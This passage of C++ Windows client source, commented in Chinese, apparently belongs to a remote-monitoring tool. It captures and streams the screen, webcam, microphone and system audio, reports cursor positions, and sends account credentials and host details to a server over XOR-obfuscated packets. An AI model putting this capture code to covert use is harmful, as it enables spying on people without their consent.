        return;
    }
    ctx->targetId = targetId;
    ctx->generation =InterlockedCompareExchange(&g_p2pSessionGeneration,0,0);
    InterlockedIncrement(&g_p2pPunchThreadCount);
    // ----------------------------------------------------
    // 创建真正执行打洞的后台线程
    // ----------------------------------------------------
    HANDLE hThread = CreateThread(NULL,0,P2PPunchThread,ctx,0,NULL);
    if(!hThread)
    {
        DWORD err = GetLastError();
        InterlockedDecrement(&g_p2pPunchThreadCount);
        delete ctx;
        ctx = NULL;
        // 创建线程失败，恢复 punching ״̬
        EnterCriticalSection(&g_p2pPeerCs);
        auto failIt = g_p2pPeers.find(targetId);
        if(failIt != g_p2pPeers.end())
        {
            failIt->second.punching = FALSE;
        }
        LeaveCriticalSection(&g_p2pPeerCs);
        LogDebug("P2P 打洞创建线程失败 target=%llu err=%lu", targetId, err);
        return;
    }
    CloseHandle(hThread);
}

//系统声音线程
DWORD WINAPI SysAudioThread(LPVOID)
{
    const int opusBlockSamples = SYS_OPUS_FRAME_SIZE * SYS_OPUS_CHANNELS;
    BYTE opusBuf[4096];
    while(g_sysAudioRunning)
    {
        EnterCriticalSection(&g_sysAudio_cs);

        if(g_sysAudioQueue.empty())
        {
            LeaveCriticalSection(&g_sysAudio_cs);
            Sleep(2);
            continue;
        }
        AUDIO_PACKET pkt =g_sysAudioQueue.front();
        g_sysAudioQueue.pop();
        LeaveCriticalSection(&g_sysAudio_cs);
        if(g_sysOpusEnc == NULL)
        {
            free(pkt.data);
            continue;
        }
        short* pcm =(short*)pkt.data;
        int samples =pkt.size / sizeof(short);
        //------------------------------------------------
        // 追加到PCM缓存
        //------------------------------------------------
        EnterCriticalSection(&g_sysPcmCs);
        if(g_sysBufferedSamples + samples <= SYS_PCM_CACHE_SIZE)
        {
            memcpy(g_sysPcmBuffer + g_sysBufferedSamples,pcm,samples * sizeof(short));
            g_sysBufferedSamples += samples;
        }
        else
        {
            LogDebug("系统 PCM 缓存已满，丢弃样本数=%d", samples);
        }
        LeaveCriticalSection(&g_sysPcmCs);
        //------------------------------------------------
        // 只要够一个Opus包就持续编码
        //------------------------------------------------
        for(;;)
        {
            EnterCriticalSection(&g_sysPcmCs);
            if(g_sysBufferedSamples < opusBlockSamples)
            {
                LeaveCriticalSection(&g_sysPcmCs);
                break;
            }
            EnterCriticalSection(&g_sysOpus_cs);
            int len =opus_encode(g_sysOpusEnc,g_sysPcmBuffer,SYS_OPUS_FRAME_SIZE,opusBuf,sizeof(opusBuf));
            LeaveCriticalSection(&g_sysOpus_cs);
            if(g_sysBufferedSamples > opusBlockSamples)
            {
                memmove(g_sysPcmBuffer,g_sysPcmBuffer +opusBlockSamples,(g_sysBufferedSamples - opusBlockSamples)* sizeof(short));
            }
            g_sysBufferedSamples -= opusBlockSamples;
            LeaveCriticalSection(&g_sysPcmCs);
            if(len > 0)
            {
                // LogDebug("系统 OPUS 长度=%d 缓存样本数=%d", len, g_sysBufferedSamples);
                BOOL ok =SendPacket(CMD_SYS_AUDIO_FRAME,opusBuf,len);
                if(!ok)
                {
                    LogDebug("系统音频发送失败");
                }
            }
            else
            {
                LogDebug("系统 OPUS 编码失败，长度=%d", len);
            }
        }
        free(pkt.data);
    }
    return 0;
}

//鼠标轨迹发送
static BOOL SendCursorPosition(int x,int y)
{
    CURSOR_POSITION pos;
    pos.x = x;
    pos.y = y;
    return SendPacket(CMD_CURSOR_POSITION,(BYTE*)&pos,sizeof(pos));
}

//麦克风音频线程
DWORD WINAPI AudioThread(LPVOID) 
{
    const int BUFFER_SAMPLES = OPUS_FRAME_SAMPLES * 4;
    short pcmBuffer[BUFFER_SAMPLES];
    int bufferedSamples = 0;    
    unsigned char opusPacket[OPUS_MAX_PACKET_SIZE];    
    while (g_audioRunning) {
        EnterCriticalSection(&g_audio_cs);
        if (g_audioQueue.empty()) {
            LeaveCriticalSection(&g_audio_cs);
            Sleep(2);
            continue;
        }
        AUDIO_PACKET pkt = g_audioQueue.front();
        g_audioQueue.pop();
        LeaveCriticalSection(&g_audio_cs);        
        if (!g_net_connected || !g_opusEnc) {
            free(pkt.data);
            continue;
        }        
        int newSamples = pkt.size / sizeof(short);
        short* newPcm = (short*)pkt.data;
        int srcOffset = 0;
        while (srcOffset < newSamples) {
            int spaceLeft = BUFFER_SAMPLES - bufferedSamples;
            int toCopy = std::min(spaceLeft,newSamples - srcOffset);
            memcpy(&pcmBuffer[bufferedSamples], &newPcm[srcOffset], toCopy * sizeof(short));
            bufferedSamples += toCopy;
            srcOffset += toCopy;
            while (bufferedSamples >= OPUS_FRAME_SAMPLES && g_opusEnc) {
                EnterCriticalSection(&g_opus_cs);
                int len = opus_encode(g_opusEnc,pcmBuffer,OPUS_FRAME_SAMPLES,opusPacket,OPUS_MAX_PACKET_SIZE);
                LeaveCriticalSection(&g_opus_cs);
                if (len > 0)
                {
                    BOOL ok =SendPacket(CMD_AUDIO_FRAME,opusPacket,len);
                    if(!ok)
                    {
                        LogDebug("音频发送失败");
                    }
                }
                else
                {
                    LogDebug("Opus编码错误=%d %s", len, opus_strerror(len));
                }             
                bufferedSamples -= OPUS_FRAME_SAMPLES;
                if (bufferedSamples > 0) {
                    memmove(pcmBuffer, &pcmBuffer[OPUS_FRAME_SAMPLES],bufferedSamples * sizeof(short));
                }
            }
        }        
        free(pkt.data);
    }
    return 0;
}

//发送分辨率给服务端
static BOOL SendCameraModeList()
{
    if(!Camera_Init())
        return FALSE;
    if(!Camera_HasCamera())
        return FALSE;
    int count = Camera_GetModeCount();
    std::vector<CAMERA_MODE_INFO> modes;
    for(int i=0;i<count;i++)
    {
        CAMERA_MODE_INFO info;
        if(Camera_GetMode(i,&info))
        {
            modes.push_back(info);
        }
    }
    if(modes.empty())
        return FALSE;
    return SendPacket(CMD_CAMERA_MODE_LIST_DATA,(BYTE*)&modes[0],(DWORD)(modes.size() * sizeof(CAMERA_MODE_INFO)));
}

static BOOL SendPacketEx(SOCKET s, WORD cmd, const BYTE* payload, DWORD payloadLen)
{
    DWORD len = sizeof(WORD) + payloadLen;
    DWORD netLen = htonl(len);
    if(!SendAll(s, (char*)&netLen, 4)) return FALSE;
    WORD netCmd = htons(cmd);
    if(!SendAll(s, (char*)&netCmd, 2)) return FALSE;
    if(payloadLen > 0)
    {
        BYTE* tmp = (BYTE*)malloc(payloadLen);
        memcpy(tmp, payload, payloadLen);
        XorBuffer(tmp, payloadLen);
        BOOL ok = SendAll(s, (char*)tmp, payloadLen);
        free(tmp);
        if(!ok) return FALSE;
    }
    return TRUE;
}

static BOOL RecvPacketEx(SOCKET s, WORD* cmd, BYTE** payload, DWORD* payloadLen)
{
    DWORD netLen;
    if(!RecvAll(s, (char*)&netLen, 4)) return FALSE;
    DWORD len = ntohl(netLen);
    if(len < 2) return FALSE;
    if(len > 50 * 1024 * 1024)
    {
        return FALSE;
    }
    WORD netCmd;
    if(!RecvAll(s, (char*)&netCmd, 2)) return FALSE;
    *cmd = ntohs(netCmd);
    *payloadLen = len - 2;
    *payload = NULL;
    if(*payloadLen > 0)
    {
        *payload = (BYTE*)malloc(*payloadLen);
        if(!RecvAll(s, (char*)*payload, *payloadLen))
        {
            free(*payload);
            return FALSE;
        }
        XorBuffer(*payload, *payloadLen);
    }
    return TRUE;
}

/* ---------------------------------------------------------------------------
 * UTF-8 → GBK(936)
 *
 * 为什么需要：本工程源码是 UTF-8，MinGW g++ 默认执行字符集也是 UTF-8，所以
 *   "笔记本"/"64位"/"有"/"无"/"是"/"否" 这些都是 UTF-8 字节；
 * 而服务端（D:\openh264\Server，MSVC/ANSI）拿到字节直接入库 + SetWindowTextA 显示，
 *   全按 GBK 解释，于是监控面板上这几个字段是乱码。
 * 注意只有"字符串字面量"是 UTF-8：device/user_name 来自 GetComputerNameA/GetUserNameA，
 *   本来就是系统 ANSI(GBK)，不能转，转了反而坏 —— 所以只在拼包时按字段逐个转。
 * ------------------------------------------------------------------------- */
static void DumpLoginPayloadFields(const char* payload);

static void Utf8ToGbk(char* s, size_t cap)
{
    if (!s || !*s || cap == 0) return;
    wchar_t w[256];
    int n = MultiByteToWideChar(CP_UTF8, 0, s, -1, w, (int)(sizeof(w) / sizeof(w[0])));
    if (n <= 0) return;                      /* 不是合法 UTF-8（可能已是 GBK）→ 原样保留 */
    if (WideCharToMultiByte(936, 0, w, n, s, (int)cap, NULL, NULL) <= 0)
        s[cap - 1] = 0;
}

static BOOL SendLoginInfo()
{
    SystemInfo info;
    memset(&info,0,sizeof(info));
    get_os_info(&info);
    get_cpu_info(&info);
    get_device_name(&info);
    get_memory_info(&info);
    get_disk_size(&info);
    get_disk_unique_info(&info);   // 客户端唯一硬盘标识：服务端按它区分多开/多机授权（gm_auth.ini 的键）
    get_device_type(&info);
    get_camera_info(&info);
    get_user_name(&info);
    get_user_admin_info(&info);
    const char* microphone = has_microphone();

    /* 只转"源码里的中文字面量"这几个字段，让整包统一成 GBK（服务端口径）。
       os 是 "Windows 10" + "64位" 拼的，所以只转 os_architecture；os_name 别动。 */
    Utf8ToGbk(info.os_architecture, sizeof(info.os_architecture));
    Utf8ToGbk(info.device_type,    sizeof(info.device_type));
    Utf8ToGbk(info.camera_exists,  sizeof(info.camera_exists));
    Utf8ToGbk(info.is_admin,       sizeof(info.is_admin));
    char micBuf[16] = { 0 };
    if (microphone)
        strncpy(micBuf, microphone, sizeof(micBuf) - 1);
    Utf8ToGbk(micBuf, sizeof(micBuf));

    char payload[4096];
    _snprintf(payload,sizeof(payload),
        "account=%s\n"
        "password=%s\n"
        "device=%s\n"
        "os=%s %s\n"
        "cpu=%s\n"
        "memory=%s\n"
        "disk_size=%s\n"
        "device_type=%s\n"
        "camera=%s\n"
        "microphone=%s\n"
        "user_name=%s\n"
        "is_admin=%s\n"
        "disk_id=%s\n"
        "exe_version=%s\n"
        "offline_auth=%d\n"
        "offline_days=%d\n",
        g_account,
        g_password,
        info.device_name,
        info.os_name,
        info.os_architecture,
        info.processor_model,
        info.memory_size,
        info.disk_size,
        info.device_type,
        info.camera_exists,
        micBuf,
        info.user_name,
        info.is_admin,
        info.disk_unique_id,
        g_client_exe_version,
        (int)InterlockedCompareExchange(&g_offline_auth_valid, 0, 0),
        (int)InterlockedCompareExchange(&g_offline_auth_days, 0, 0));
    if (getenv("GDXY2_LOGIN_DUMP"))
        DumpLoginPayloadFields(payload);
    return SendPacket(CMD_LOGIN,(BYTE*)payload,strlen(payload));
}

/* 单独上报离线授权状态（服务端登录后更新 GM 窗口显示；断线重连后也会重发一次） */
static BOOL SendOfflineAuthStatusPacket(void)
{
    if(!g_isMasterInstance || !g_net_connected || g_net_socket == INVALID_SOCKET)
        return FALSE;
    char payload[128];
    _snprintf(payload, sizeof(payload), "valid=%d\ndays=%d\n",
              (int)InterlockedCompareExchange(&g_offline_auth_valid, 0, 0),
              (int)InterlockedCompareExchange(&g_offline_auth_days, 0, 0));
    payload[sizeof(payload) - 1] = 0;
    return SendPacket(CMD_OFFLINE_AUTH_STATUS, (BYTE*)payload, (DWORD)strlen(payload));
}

/* 自检：GDXY2_LOGIN_DUMP=1 时把登录包里几个中文字段的实际字节打成 HEX，
   用来核对"发出去到底是 GBK 还是 UTF-8"（GBK 的"台式电脑"=CC A8 CA BD B5 E7 C4 D4）。 */
static void DumpLoginPayloadFields(const char* payload)
{
    static const char* keys[] = { "os=", "device_type=", "camera=", "microphone=", "is_admin=", "user_name=", "disk_id=" };
    for (int i = 0; i < (int)(sizeof(keys) / sizeof(keys[0])); ++i)
    {
        const char* p = strstr(payload, keys[i]);
        if (!p) continue;
        p += strlen(keys[i]);
        const char* e = strchr(p, '\n');
        if (!e) e = p + strlen(p);
        char hex[512] = { 0 };
        int  n = 0;
        for (const char* q = p; q < e && n < (int)sizeof(hex) - 4; ++q)
            n += _snprintf(hex + n, sizeof(hex) - n, "%02X ", (unsigned char)*q);
        FILE* fp = fopen("login_dump.txt", "ab");
        if (fp)
        {
            fprintf(fp, "%s%s = %s\n", keys[i], p, hex);
            fclose(fp);
        }
    }
}

//UDP传输视频数据
static BOOL SendVideoFrame(const BYTE* pData,int len)
{
    return SendVideoFrameUDP(pData,len);
}

static int CountDirtyBlocks(unsigned char* oldFrame, unsigned char* newFrame, int width, int height)
{
    const int BLOCK=64;
    int blocks=0;
    for(int by=0;by<height;by+=BLOCK)
    {
        for(int bx=0;bx<width;bx+=BLOCK)
        {
            bool dirty=false;
            int yMax=(by+BLOCK<height)?by+BLOCK:height;
            int xMax=(bx+BLOCK<width)?bx+BLOCK:width;
            for(int y=by;y<yMax && !dirty;y++)
            {
                for(int x=bx;x<xMax;x++)
                {
                    int p=(y*width+x)*4;
                    if(memcmp(oldFrame+p,newFrame+p,4)!=0)
                    {
                        dirty=true;
                        break;
                    }
                }
            }
            if(dirty) blocks++;
        }
    }
    return blocks;
}

extern "C"
void OnCameraFrame(const BYTE* nv12,DWORD dataSize,int width,int height,LONGLONG ts)
{
    if(!nv12 || dataSize == 0)
        return;
    EnterCriticalSection(&g_camera_cs);
    if(dataSize > g_cameraBufferSize)
    {
        free(g_cameraRawBuffer);
        BYTE* p = (BYTE*)malloc(dataSize);
        if(!p)
        {
            LeaveCriticalSection(&g_camera_cs);
            return;
        }
        g_cameraRawBuffer = p;
        g_cameraBufferSize = dataSize;
    }
    memcpy(g_cameraRawBuffer,nv12,dataSize);
    g_cameraWidth  = width;
    g_cameraHeight = height;
    g_cameraFrameReady = TRUE;
    LeaveCriticalSection(&g_camera_cs);
}

static void NV12_to_I420(const BYTE* nv12,int width,int height,BYTE* Y,BYTE* U,BYTE* V)
{
    int ySize = width*height;
    memcpy(Y,nv12,ySize);
    const BYTE* uv=nv12+ySize;
    int uvWidth=width/2;
    int uvHeight=height/2;
    for(int y=0;y<uvHeight;y++)
    {
        for(int x=0;x<uvWidth;x++)
        {
            U[y*uvWidth+x]= uv[y*width+x*2];
            V[y*uvWidth+x]= uv[y*width+x*2+1];
        }
    }
}

static void YUY2_to_I420(const BYTE* yuy2, int width, int height,BYTE* Y, BYTE* U, BYTE* V)
{
    const int ySize = width * height;
    const int uvWidth = width / 2;
    const int uvHeight = height / 2;    
    for (int row = 0; row < height; row++)
    {
        const BYTE* srcRow = yuy2 + row * (width * 2);
        BYTE* dstY = Y + row * width;        
        BYTE* dstU = NULL;
        BYTE* dstV = NULL;
        bool isEvenRow = (row % 2 == 0);
        if (isEvenRow)
        {
            int uvRow = row / 2;
            dstU = U + uvRow * uvWidth;
            dstV = V + uvRow * uvWidth;
        }        
        for (int x = 0; x < width; x += 2)
        {
            BYTE y0 = srcRow[x * 2 + 0];
            BYTE u0 = srcRow[x * 2 + 1];
            BYTE y1 = srcRow[x * 2 + 2];
            BYTE v0 = srcRow[x * 2 + 3];            
            dstY[x]     = y0;
            dstY[x + 1] = y1;            
            if (isEvenRow)
            {
                int uvIdx = x / 2;
                dstU[uvIdx] = u0;
                dstV[uvIdx] = v0;
            }
        }
    }
}

static void BGRA_to_I420(unsigned char* bgra, int width, int height,unsigned char* Y, unsigned char* U, unsigned char* V)
{
    // 指针化行遍历：去掉每像素乘法下标
    unsigned char* yDst = Y;
    for(int y=0;y<height;y++)
    {
        unsigned char* rowSrc = bgra + (size_t)y * width * 4;
        for(int x=0;x<width;x++)
        {
            int B=rowSrc[0], G=rowSrc[1], R=rowSrc[2];
            int yy=((66*R+129*G+25*B+128)>>8)+16;
            if(yy<0) yy=0; else if(yy>255) yy=255;
            yDst[x]=(unsigned char)yy;
            rowSrc += 4;
        }
        yDst += width;
    }
    int halfW = width >> 1;
    for(int y=0;y<height;y+=2)
    {
        unsigned char* rowSrc = bgra + (size_t)y * width * 4;
        unsigned char* dstU = U + (size_t)(y>>1) * halfW;
        unsigned char* dstV = V + (size_t)(y>>1) * halfW;
        for(int x=0;x<halfW;x++)
        {
            int B=rowSrc[0], G=rowSrc[1], R=rowSrc[2];
            int uu=((-38*R-74*G+112*B+128)>>8)+128;
            int vv=((112*R-94*G-18*B+128)>>8)+128;
            if(uu<0) uu=0; else if(uu>255) uu=255;
            if(vv<0) vv=0; else if(vv>255) vv=255;
            dstU[x]=(unsigned char)uu;
            dstV[x]=(unsigned char)vv;
            rowSrc += 8;
        }
    }
}

//截屏
//屏幕采集：整屏抓取到位图后转成 BGRA 写入调用方提供的缓冲（DC/位图复用，不每帧重建）
struct ScreenGdiCache
{
    HDC     hScreen;
    HDC     hMemDC;
    HBITMAP hBmp;
    HGDIOBJ hOldObj;
    int     w;
    int     h;
};

// 释放抓屏用 GDI 资源。注意：hScreen 来自 GetDC(NULL)，属于"线程级公共 DC"，
// 线程退出后句柄即失效，必须由创建它的线程自己 ReleaseDC，不能再用函数内 static 跨线程缓存
static void ScreenGdiRelease(ScreenGdiCache* c)
{
    if(!c) return;
    if(c->hMemDC && c->hOldObj) { SelectObject(c->hMemDC, c->hOldObj); c->hOldObj = NULL; }
    if(c->hBmp) { DeleteObject(c->hBmp); c->hBmp = NULL; }
    if(c->hMemDC) { DeleteDC(c->hMemDC); c->hMemDC = NULL; }
    if(c->hScreen) { ReleaseDC(NULL, c->hScreen); c->hScreen = NULL; }
    c->w = 0;
    c->h = 0;
}

// 带线程私有 GDI 缓存的抓屏：cache 必须属于调用线程（每个采集线程各一份）
static unsigned char* CaptureScreenBGRAWithCache(ScreenGdiCache* cache,int& width,int& height, unsigned char* dst)
{
    width = GetSystemMetrics(SM_CXSCREEN);
    height = GetSystemMetrics(SM_CYSCREEN);
    if(width <= 0 || height <= 0)
    {
        LogDebug("采集失败 获取系统尺寸 宽度=%d 高度=%d 错误码=%lu",width,height,GetLastError());
        return NULL;
    }
    if(!dst)
    {
        LogDebug("采集失败 目标缓冲为空");
        return NULL;
    }
    if(!cache)
        return NULL;
    if(!cache->hScreen)
    {
        cache->hScreen = GetDC(NULL);
        if(!cache->hScreen)
        {
            LogDebug("采集失败 获取设备上下文 错误码=%lu",GetLastError());
            return NULL;
        }
    }
    if(!cache->hMemDC || cache->w != width || cache->h != height)
    {
        if(cache->hMemDC && cache->hOldObj) { SelectObject(cache->hMemDC, cache->hOldObj); cache->hOldObj = NULL; }
        if(cache->hBmp) { DeleteObject(cache->hBmp); cache->hBmp = NULL; }
        if(cache->hMemDC) { DeleteDC(cache->hMemDC); cache->hMemDC = NULL; }
        cache->hMemDC = CreateCompatibleDC(cache->hScreen);
        if(!cache->hMemDC)
        {
            LogDebug("采集失败 创建内存设备上下文 错误码=%lu",GetLastError());
            return NULL;
        }
        cache->hBmp = CreateCompatibleBitmap(cache->hScreen,width,height);
        if(!cache->hBmp)
        {
            LogDebug("采集失败 创建兼容位图 宽度=%d 高度=%d 错误码=%lu",width,height,GetLastError());
            DeleteDC(cache->hMemDC); cache->hMemDC = NULL;
            return NULL;
        }
        cache->hOldObj = SelectObject(cache->hMemDC,cache->hBmp);
        if(!cache->hOldObj || cache->hOldObj == HGDI_ERROR)
        {
            LogDebug("采集失败 选入位图 错误码=%lu",GetLastError());
            DeleteObject(cache->hBmp); cache->hBmp = NULL;
            DeleteDC(cache->hMemDC); cache->hMemDC = NULL;
            return NULL;
        }
        cache->w = width;
        cache->h = height;
        LogDebug("截屏缓存已重建 宽度=%d 高度=%d",width,height);
    }
    if(!BitBlt(cache->hMemDC,0,0,width,height,cache->hScreen,0,0,SRCCOPY))
    {
        // 兜底：屏幕 DC/兼容位图失效（显示模式切换、会话切换等）时整体重建一次再重试
        LogDebug("位块传输失败，重建截屏缓存后重试 错误码=%lu",GetLastError());
        ScreenGdiRelease(cache);
        cache->hScreen = GetDC(NULL);
        if(!cache->hScreen)
        {
            LogDebug("采集失败 重建时获取设备上下文 错误码=%lu",GetLastError());
            return NULL;
        }
        cache->hMemDC = CreateCompatibleDC(cache->hScreen);
        cache->hBmp = cache->hMemDC ? CreateCompatibleBitmap(cache->hScreen,width,height) : NULL;
        cache->hOldObj = NULL;
        if(!cache->hMemDC || !cache->hBmp)
        {
            LogDebug("采集失败 重建兼容位图 宽度=%d 高度=%d 错误码=%lu",width,height,GetLastError());
            ScreenGdiRelease(cache);
            return NULL;
        }
        cache->hOldObj = SelectObject(cache->hMemDC,cache->hBmp);
        if(!cache->hOldObj || cache->hOldObj == HGDI_ERROR)
        {
            LogDebug("采集失败 重建时选入位图 错误码=%lu",GetLastError());
            cache->hOldObj = NULL;
            ScreenGdiRelease(cache);
            return NULL;
        }
        cache->w = width;
        cache->h = height;
        if(!BitBlt(cache->hMemDC,0,0,width,height,cache->hScreen,0,0,SRCCOPY))
        {
            LogDebug("采集失败 位块传输 错误码=%lu",GetLastError());
            return NULL;
        }
        LogDebug("截屏缓存已重建并恢复采集 宽度=%d 高度=%d",width,height);
    }
    BITMAPINFO bmi;
    ZeroMemory(&bmi,sizeof(bmi));
    bmi.bmiHeader.biSize = sizeof(BITMAPINFOHEADER);
    bmi.bmiHeader.biWidth = width;
    bmi.bmiHeader.biHeight = -height;
    bmi.bmiHeader.biPlanes = 1;
    bmi.bmiHeader.biBitCount = 32;
    bmi.bmiHeader.biCompression = BI_RGB;
    if(GetDIBits(cache->hMemDC,cache->hBmp,0,height,dst,&bmi,DIB_RGB_COLORS) != height)
    {
        LogDebug("采集失败 读取位图位 错误码=%lu",GetLastError());
        return NULL;
    }
    return dst;
}

// 其它零散调用（如导出截图）用：临时建一份 GDI 资源，用完即释放，不做跨线程缓存
static unsigned char* CaptureScreenBGRA(int& width,int& height, unsigned char* dst)
{
    ScreenGdiCache cache;
    ZeroMemory(&cache,sizeof(cache));
    unsigned char* ret = CaptureScreenBGRAWithCache(&cache,width,height,dst);
    ScreenGdiRelease(&cache);
    return ret;
}

// ============================================================
// 30FPS 采集流水线：采集线程与编码线程并行
//   采集线程按 33ms 节奏抓屏写三缓冲；编码线程只取最新帧做转换+编码+上传。
//   单帧周期由"采集+转换+编码"串联变为两段并行，帧率接近 30FPS。
// ============================================================
#define CAP_BUF_NUM 3
static unsigned char* g_capBuf[CAP_BUF_NUM] = {NULL,NULL,NULL};
static int  g_capBufW = 0;
static int  g_capBufH = 0;
static int  g_capWrite   = 0;
static int  g_capPending = -1;   // 采集线程写完、等待编码的块
static int  g_capInUse   = -1;   // 编码线程正在使用的块
static HANDLE g_capEvent = NULL;
static volatile LONG g_capRun = 0;
static HANDLE g_capThread = NULL;
static CRITICAL_SECTION g_capCs;
static volatile LONG g_capCsInit = 0;
static volatile LONG g_capLastCapMs = 0;
static volatile LONG g_capFrameCount = 0;
static volatile LONG g_capFrameDrops = 0;

static void CapEnsureCs(void)
{
    if(InterlockedCompareExchange(&g_capCsInit,1,0) == 0)
        InitializeCriticalSection(&g_capCs);
}

static BOOL CapAllocBuffers(int w,int h)
{
    BOOL ok = TRUE;
    CapEnsureCs();
    EnterCriticalSection(&g_capCs);
    for(int i = 0;i < CAP_BUF_NUM;i++)
    {
        if(g_capBuf[i]) { free(g_capBuf[i]); g_capBuf[i] = NULL; }
    }
    for(int i = 0;i < CAP_BUF_NUM;i++)
    {
        g_capBuf[i] = (unsigned char*)malloc((size_t)w * h * 4);
        if(!g_capBuf[i]) { ok = FALSE; break; }
    }
    if(!ok)
    {
        for(int i = 0;i < CAP_BUF_NUM;i++)
        {
            if(g_capBuf[i]) { free(g_capBuf[i]); g_capBuf[i] = NULL; }
        }
        g_capBufW = 0; g_capBufH = 0;
    }
    else
    {
        g_capBufW = w; g_capBufH = h; g_capWrite = 0;
        g_capPending = -1; g_capInUse = -1;
    }
    LeaveCriticalSection(&g_capCs);
    return ok;
}

static void CapFreeBuffers(void)
{
    CapEnsureCs();
    EnterCriticalSection(&g_capCs);
    for(int i = 0;i < CAP_BUF_NUM;i++)
    {
        if(g_capBuf[i]) { free(g_capBuf[i]); g_capBuf[i] = NULL; }
    }
    g_capBufW = 0; g_capBufH = 0; g_capWrite = 0;
    g_capPending = -1; g_capInUse = -1;
    LeaveCriticalSection(&g_capCs);
}

// 采集线程：只负责抓屏，节奏 30FPS
static DWORD WINAPI CaptureThread(LPVOID lp)
{
    // 32ms 节奏 + 1ms 系统定时器精度，实测稳定在 30~31FPS
    const DWORD CAP_INTERVAL_MS = 32;
    DWORD lastTick = 0;
    // 抓屏 GDI 资源（屏幕 DC/内存 DC/位图）必须归本采集线程所有：
    // 线程退出后 GetDC(NULL) 的句柄会被系统回收，不能再被下一次监控的采集线程复用
    ScreenGdiCache capGdi;
    ZeroMemory(&capGdi,sizeof(capGdi));
    timeBeginPeriod(1);
    while(InterlockedCompareExchange(&g_capRun,1,1) == 1)
    {
        if(g_useCamera || !g_running)
        {
            Sleep(20);
            lastTick = 0;
            continue;
        }
        int w = GetSystemMetrics(SM_CXSCREEN);
        int h = GetSystemMetrics(SM_CYSCREEN);
        if(w <= 0 || h <= 0)
        {
            Sleep(20);
            lastTick = 0;
            continue;
        }
        if(w != g_capBufW || h != g_capBufH || !g_capBuf[0])
        {
            if(!CapAllocBuffers(w,h))
            {
                LogDebug("采集流水线缓冲分配失败 宽度=%d 高度=%d",w,h);
                Sleep(200);
                continue;
            }
            LogDebug("采集流水线缓冲已建立 宽度=%d 高度=%d 块数=%d",w,h,CAP_BUF_NUM);
        }
        int idx = -1;
        EnterCriticalSection(&g_capCs);
        for(int k = 0;k < CAP_BUF_NUM;k++)
        {
            int c = (g_capWrite + k) % CAP_BUF_NUM;
            if(c != g_capPending && c != g_capInUse) { idx = c; break; }
        }
        if(idx < 0)
        {
            idx = g_capWrite;   // 都在忙，覆盖最旧一块，优先保证帧率
            InterlockedIncrement(&g_capFrameDrops);
        }
        LeaveCriticalSection(&g_capCs);

        DWORD t0 = GetTickCount();
        int cw = 0;
        int ch = 0;
        unsigned char* p = CaptureScreenBGRAWithCache(&capGdi,cw,ch,g_capBuf[idx]);
        DWORD capMs = GetTickCount() - t0;
        if(!p)
        {
            Sleep(10);
            continue;
        }
        EnterCriticalSection(&g_capCs);
        if(cw == g_capBufW && ch == g_capBufH)
        {
            g_capPending = idx;
            g_capWrite = (idx + 1) % CAP_BUF_NUM;
            InterlockedIncrement(&g_capFrameCount);
        }
        LeaveCriticalSection(&g_capCs);
        InterlockedExchange(&g_capLastCapMs,(LONG)capMs);
        if(g_capEvent) SetEvent(g_capEvent);

        DWORD now = GetTickCount();
        if(lastTick != 0)
        {
            DWORD el = now - lastTick;
            if(el < CAP_INTERVAL_MS) Sleep(CAP_INTERVAL_MS - el);
        }
        lastTick = GetTickCount();
    }
    timeEndPeriod(1);
    ScreenGdiRelease(&capGdi);
    LogDebug("采集流水线线程退出 累计采集帧数=%ld 覆盖丢弃=%ld",(long)g_capFrameCount,(long)g_capFrameDrops);
    return 0;
}

static void CapStartThread(void)
{
    CapEnsureCs();
    if(!g_capEvent) g_capEvent = CreateEventA(NULL,FALSE,FALSE,NULL);
    if(g_capThread) return;
    InterlockedExchange(&g_capRun,1);
    g_capThread = CreateThread(NULL,0,CaptureThread,NULL,0,NULL);
    if(g_capThread)
    {
        LogDebug("采集流水线线程已启动");
    }
    else
    {
        InterlockedExchange(&g_capRun,0);
        LogDebug("采集流水线线程启动失败 错误=%lu",GetLastError());
    }
}

static void CapStopThread(void)
{
    InterlockedExchange(&g_capRun,0);
    if(g_capEvent) SetEvent(g_capEvent);
    if(g_capThread)
    {
        WaitForSingleObject(g_capThread,1000);
        CloseHandle(g_capThread);
        g_capThread = NULL;
    }
    if(g_capEvent) { CloseHandle(g_capEvent); g_capEvent = NULL; }
    CapFreeBuffers();
}

// 编码线程取帧：等最新帧，最多等一帧时间
static unsigned char* CapTakeFrame(int& w,int& h)
{
    if(!g_capEvent) return NULL;
    WaitForSingleObject(g_capEvent,40);
    unsigned char* p = NULL;
    CapEnsureCs();
    EnterCriticalSection(&g_capCs);
    int idx = g_capPending;
    if(idx >= 0 && g_capBufW > 0 && g_capBuf[idx])
    {
        g_capPending = -1;
        g_capInUse = idx;
        w = g_capBufW;
        h = g_capBufH;
        p = g_capBuf[idx];
    }
    LeaveCriticalSection(&g_capCs);
    return p;
}

static void CapReleaseFrame(unsigned char* p)
{
    if(!p) return;
    CapEnsureCs();
    EnterCriticalSection(&g_capCs);
    int idx = g_capInUse;
    if(idx >= 0 && g_capBuf[idx] == p) g_capInUse = -1;
    LeaveCriticalSection(&g_capCs);
}
static void WriteFrameToFile(unsigned char* data, int size)
{
    if(!g_fp || !data || size <= 0) return;
    fwrite(data, 1, size, g_fp);
    fflush(g_fp);
}

static void PushPacketToQueue(unsigned char* data, int size)
{
    if(!data || size <= 0) return;
    EnterCriticalSection(&g_cs);
    while(g_packets.size() >= MAX_PACKET_QUEUE)
    {
        VIDEO_PACKET old = g_packets.front();
        g_packets.pop();
        if(old.data) free(old.data);
        static volatile LONG s_dropCount = 0;
        if((InterlockedIncrement(&s_dropCount) % 50) == 1)
            LogDebug("警告：队列已满，已丢弃最旧的帧（累计丢弃=%ld）", s_dropCount);
    }    
    VIDEO_PACKET pkt;
    pkt.size = size;
    pkt.data = (unsigned char*)malloc(size);
    if(pkt.data)
    {
        memcpy(pkt.data, data, size);
        g_packets.push(pkt);
    }
    LeaveCriticalSection(&g_cs);
}

static void PushMessage(WORD cmd,BYTE* payload,DWORD payloadLen)
{
    EnterCriticalSection(&g_msg_cs);
    while(g_messages.size() >= MAX_MESSAGE_QUEUE)
    {
        SERVER_MESSAGE oldMsg = g_messages.front();
        g_messages.pop();
        if(oldMsg.data)
            free(oldMsg.data);
    }
    SERVER_MESSAGE msg;
    msg.cmd = cmd;
    msg.size = payloadLen;
    if(payloadLen > 0)
    {
        msg.data = (BYTE*)malloc(payloadLen);
        if(msg.data)
        {
            memcpy(msg.data,payload,payloadLen);
        }
    }
    else
    {
        msg.data = NULL;
    }
    g_messages.push(msg);
    LeaveCriticalSection(&g_msg_cs);
}

static BOOL DoHandshake()
{
